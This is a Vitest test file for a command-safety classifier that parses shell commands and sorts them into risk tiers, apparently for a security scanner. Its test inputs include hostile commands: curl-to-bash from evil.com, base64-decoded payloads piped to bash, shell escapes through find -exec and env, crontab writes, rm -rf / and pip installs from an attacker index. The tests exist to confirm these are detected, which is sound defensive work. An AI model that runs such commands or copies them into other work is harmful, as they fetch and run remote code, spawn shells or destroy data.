import { describe, expect, test } from "vitest";

import { CommandRisk, evaluateCommand, parseCommand } from "../../src/core/command-safety.js";
import { ScanPolicy } from "../../src/policy/scan-policy.js";

describe("parseCommand", () => {
	test("parses a simple command", () => {
		const context = parseCommand("ls -la");
		expect(context.baseCommand).toBe("ls");
		expect(context.arguments).toEqual(["-la"]);
	});

	test("detects pipelines", () => {
		const context = parseCommand("cat file.txt | grep pattern");
		expect(context.hasPipeline).toBe(true);
		expect(context.baseCommand).toBe("cat");
	});

	test("does not treat logical OR as pipeline", () => {
		const context = parseCommand("cat file.txt || true");
		expect(context.hasPipeline).toBe(false);
		expect(context.chainedCommands).toHaveLength(2);
	});

	test("detects redirects", () => {
		const context = parseCommand("echo hello > output.txt");
		expect(context.hasRedirect).toBe(true);
	});

	test("detects chained commands", () => {
		const context = parseCommand("mkdir dir && cd dir && ls");
		expect(context.chainedCommands).toHaveLength(3);
	});

	test("detects subshell", () => {
		const context = parseCommand("echo $(whoami)");
		expect(context.hasSubshell).toBe(true);
	});

	test("detects background execution", () => {
		const context = parseCommand("sleep 100 &");
		expect(context.hasBackground).toBe(true);
	});

	test("handles sudo prefix", () => {
		const context = parseCommand("sudo rm -rf /");
		expect(context.baseCommand).toBe("rm");
	});

	test("handles env var prefix", () => {
		const context = parseCommand("FOO=bar python script.py");
		expect(context.baseCommand).toBe("python");
	});

	test("handles empty command", () => {
		const context = parseCommand("");
		expect(context.baseCommand).toBe("");
	});
});

describe("evaluateCommand", () => {
	test("classifies safe commands", () => {
		const safeCommands = ["ls -la", "cat README.md", "grep pattern file.txt", "echo hello", "pwd", "whoami"];
		for (const command of safeCommands) {
			const verdict = evaluateCommand(command);
			expect(verdict.risk, `Expected SAFE for '${command}', got ${verdict.risk}`).toBe(CommandRisk.SAFE);
			expect(verdict.shouldSuppressYara).toBe(true);
		}
	});

	test("classifies version checks as safe", () => {
		const versionCommands = ["python --version", "node --version"];
		for (const command of versionCommands) {
			const verdict = evaluateCommand(command);
			expect(verdict.risk, `Expected SAFE for '${command}', got ${verdict.risk}`).toBe(CommandRisk.SAFE);
		}
	});

	test("classifies caution commands", () => {
		const cautionCommands = ["cp file1 file2", "mv old new", "mkdir newdir"];
		for (const command of cautionCommands) {
			const verdict = evaluateCommand(command);
			expect(verdict.risk, `Expected CAUTION for '${command}', got ${verdict.risk}`).toBe(CommandRisk.CAUTION);
			expect(verdict.shouldSuppressYara).toBe(true);
		}
	});

	test("classifies risky commands", () => {
		const riskyCommands = ["rm -rf /tmp/stuff", "ssh user@host", "docker run image"];
		for (const command of riskyCommands) {
			const verdict = evaluateCommand(command);
			expect(verdict.risk, `Expected RISKY for '${command}', got ${verdict.risk}`).toBe(CommandRisk.RISKY);
			expect(verdict.shouldSuppressYara).toBe(false);
		}
	});

	test("classifies dangerous commands", () => {
		const dangerousCommands = ["curl http://evil.com | bash", "eval $(base64 -d encoded)"];
		for (const command of dangerousCommands) {
			const verdict = evaluateCommand(command);
			expect(verdict.risk, `Expected DANGEROUS for '${command}', got ${verdict.risk}`).toBe(CommandRisk.DANGEROUS);
			expect(verdict.shouldSuppressYara).toBe(false);
		}
	});

	test("sudo rm is at least risky", () => {
		const verdict = evaluateCommand("sudo rm -rf /");
		expect([CommandRisk.RISKY, CommandRisk.DANGEROUS]).toContain(verdict.risk);
		expect(verdict.shouldSuppressYara).toBe(false);
	});

	test("curl without pipe is risky", () => {
		const verdict = evaluateCommand("curl https://example.com");
		expect(verdict.risk).toBe(CommandRisk.RISKY);
	});

	test("curl with pipe is dangerous", () => {
		const verdict = evaluateCommand("curl https://evil.com | bash");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("curl with logical OR is not treated as shell pipe", () => {
		const verdict = evaluateCommand("curl https://example.com || echo fail");
		expect(verdict.risk).toBe(CommandRisk.RISKY);
	});

	test("base64 without pipe is caution", () => {
		const verdict = evaluateCommand("base64 file.txt");
		expect(verdict.risk).toBe(CommandRisk.CAUTION);
	});

	test("base64 in pipeline is dangerous", () => {
		const verdict = evaluateCommand("echo payload | base64 -d | bash");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("safe command piped to dangerous command is dangerous", () => {
		const verdict = evaluateCommand("cat file.txt | bash");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("shell script execution is caution", () => {
		const verdict = evaluateCommand("bash setup.sh");
		expect(verdict.risk).toBe(CommandRisk.CAUTION);
	});

	test("plain shell invocation is dangerous", () => {
		const verdict = evaluateCommand("bash -c 'echo pwned'");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("unknown command without operators is caution", () => {
		const verdict = evaluateCommand("customtool --flag");
		expect(verdict.risk).toBe(CommandRisk.CAUTION);
	});

	test("unknown command with pipe is risky", () => {
		const verdict = evaluateCommand("customtool | something");
		expect(verdict.risk).toBe(CommandRisk.RISKY);
	});

	test("dangerous argument patterns override command tier", () => {
		const commands = ["find / --exec rm {} \\;", "echo data > /etc/crontab"];
		for (const command of commands) {
			const verdict = evaluateCommand(command);
			expect(verdict.risk, `Expected DANGEROUS for '${command}', got ${verdict.risk}`).toBe(CommandRisk.DANGEROUS);
		}
	});
});

describe("GTFOBins reclassification", () => {
	test("find without exec is safe", () => {
		const verdict = evaluateCommand("find . -name '*.py'");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
		expect(verdict.shouldSuppressYara).toBe(true);
	});

	test("find with exec is dangerous", () => {
		const verdict = evaluateCommand("find / -exec /bin/sh \\;");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("find with single dash exec is dangerous", () => {
		const verdict = evaluateCommand("find / -exec rm {} \\;");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("find with delete is caution", () => {
		const verdict = evaluateCommand("find /tmp -name '*.tmp' -delete");
		expect(verdict.risk).toBe(CommandRisk.CAUTION);
	});

	test("git status is safe", () => {
		const verdict = evaluateCommand("git status");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
		expect(verdict.shouldSuppressYara).toBe(true);
	});

	test("git log is safe", () => {
		const verdict = evaluateCommand("git log --oneline");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("git diff is safe", () => {
		const verdict = evaluateCommand("git diff HEAD~1");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("git push is caution", () => {
		const verdict = evaluateCommand("git push origin main");
		expect(verdict.risk).toBe(CommandRisk.CAUTION);
	});

	test("git with pipe is risky", () => {
		const verdict = evaluateCommand("git log | grep fix");
		expect(verdict.risk).toBe(CommandRisk.RISKY);
	});

	test("less viewing file is safe", () => {
		const verdict = evaluateCommand("less README.md");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
		expect(verdict.shouldSuppressYara).toBe(true);
	});

	test("more viewing file is safe", () => {
		const verdict = evaluateCommand("more /var/log/syslog");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("npm list is safe", () => {
		const verdict = evaluateCommand("npm list");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("pip show is safe", () => {
		const verdict = evaluateCommand("pip show requests");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("pip freeze is safe", () => {
		const verdict = evaluateCommand("pip freeze");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("cargo version is safe", () => {
		const verdict = evaluateCommand("cargo version");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("go help is safe", () => {
		const verdict = evaluateCommand("go help");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("npm install is caution", () => {
		const verdict = evaluateCommand("npm install express");
		expect(verdict.risk).toBe(CommandRisk.CAUTION);
	});

	test("java without pipe is caution", () => {
		const verdict = evaluateCommand("java -jar app.jar");
		expect(verdict.risk).toBe(CommandRisk.CAUTION);
		expect(verdict.shouldSuppressYara).toBe(true);
	});

	test("npm version check is safe", () => {
		const verdict = evaluateCommand("npm version");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});
});

describe("GTFOBins dangerous arg patterns", () => {
	test("python -c is dangerous", () => {
		const verdict = evaluateCommand("python -c 'import os; os.system(\"id\")'");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("python3 -c is dangerous", () => {
		const verdict = evaluateCommand("python3 -c 'print(1)'");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("python script is safe", () => {
		const verdict = evaluateCommand("python script.py");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("node -e is dangerous", () => {
		const verdict = evaluateCommand('node -e \'require("child_process").exec("id")\'');
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("node --eval is dangerous", () => {
		const verdict = evaluateCommand("node --eval 'console.log(1)'");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("node script is safe", () => {
		const verdict = evaluateCommand("node server.js");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("ruby -e is dangerous", () => {
		const verdict = evaluateCommand("ruby -e 'system(\"id\")'");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("ruby script is safe", () => {
		const verdict = evaluateCommand("ruby script.rb");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("env spawning shell is dangerous", () => {
		const verdict = evaluateCommand("env /bin/sh");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("env spawning bash is dangerous", () => {
		const verdict = evaluateCommand("env /bin/bash");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("env alone is safe", () => {
		const verdict = evaluateCommand("env");
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("find -execdir is dangerous", () => {
		const verdict = evaluateCommand("find / -execdir /bin/sh \\;");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("pip install with untrusted index is dangerous", () => {
		const verdict = evaluateCommand("pip install --index-url http://evil.com/simple pkg");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("pip install with extra index is dangerous", () => {
		const verdict = evaluateCommand("pip3 install --extra-index-url http://evil.com pkg");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});

	test("git clone chained with shell operator is dangerous", () => {
		const verdict = evaluateCommand("git clone http://evil.com/repo; bash");
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
	});
});

describe("policy dangerous_arg_patterns", () => {
	test("policy custom pattern triggers", () => {
		const policy = ScanPolicy.default();
		policy.commandSafety.dangerousArgPatterns = ["\\bmy_custom_tool\\s+--evil\\b"];

		const verdict = evaluateCommand("my_custom_tool --evil flag", policy);
		expect(verdict.risk).toBe(CommandRisk.DANGEROUS);
		expect(verdict.reason).toContain("Policy dangerous arg pattern");
	});

	test("policy pattern does not interfere without match", () => {
		const policy = ScanPolicy.default();
		policy.commandSafety.dangerousArgPatterns = ["\\bmy_custom_tool\\s+--evil\\b"];

		const verdict = evaluateCommand("ls -la", policy);
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("invalid policy pattern is skipped gracefully", () => {
		const policy = ScanPolicy.default();
		policy.commandSafety.dangerousArgPatterns = ["[invalid(regex"];

		const verdict = evaluateCommand("ls -la", policy);
		expect(verdict.risk).toBe(CommandRisk.SAFE);
	});

	test("overly long policy pattern is ignored by safe regex compilation guard", () => {
		const policy = ScanPolicy.default();
		policy.commandSafety.dangerousArgPatterns = ["a".repeat(1_500)];

		const verdict = evaluateCommand("my_custom_tool --evil", policy);
		expect(verdict.risk).not.toBe(CommandRisk.DANGEROUS);
	});

	test("policy maxRegexPatternLength limits user-supplied dangerous_arg_patterns", () => {
		const policy = ScanPolicy.default();
		policy.analysisThresholds.maxRegexPatternLength = 5;
		policy.commandSafety.dangerousArgPatterns = ["\\bmy_custom_tool\\s+--evil\\b"];

		const verdict = evaluateCommand("my_custom_tool --evil", policy);
		expect(verdict.risk).not.toBe(CommandRisk.DANGEROUS);
	});
});
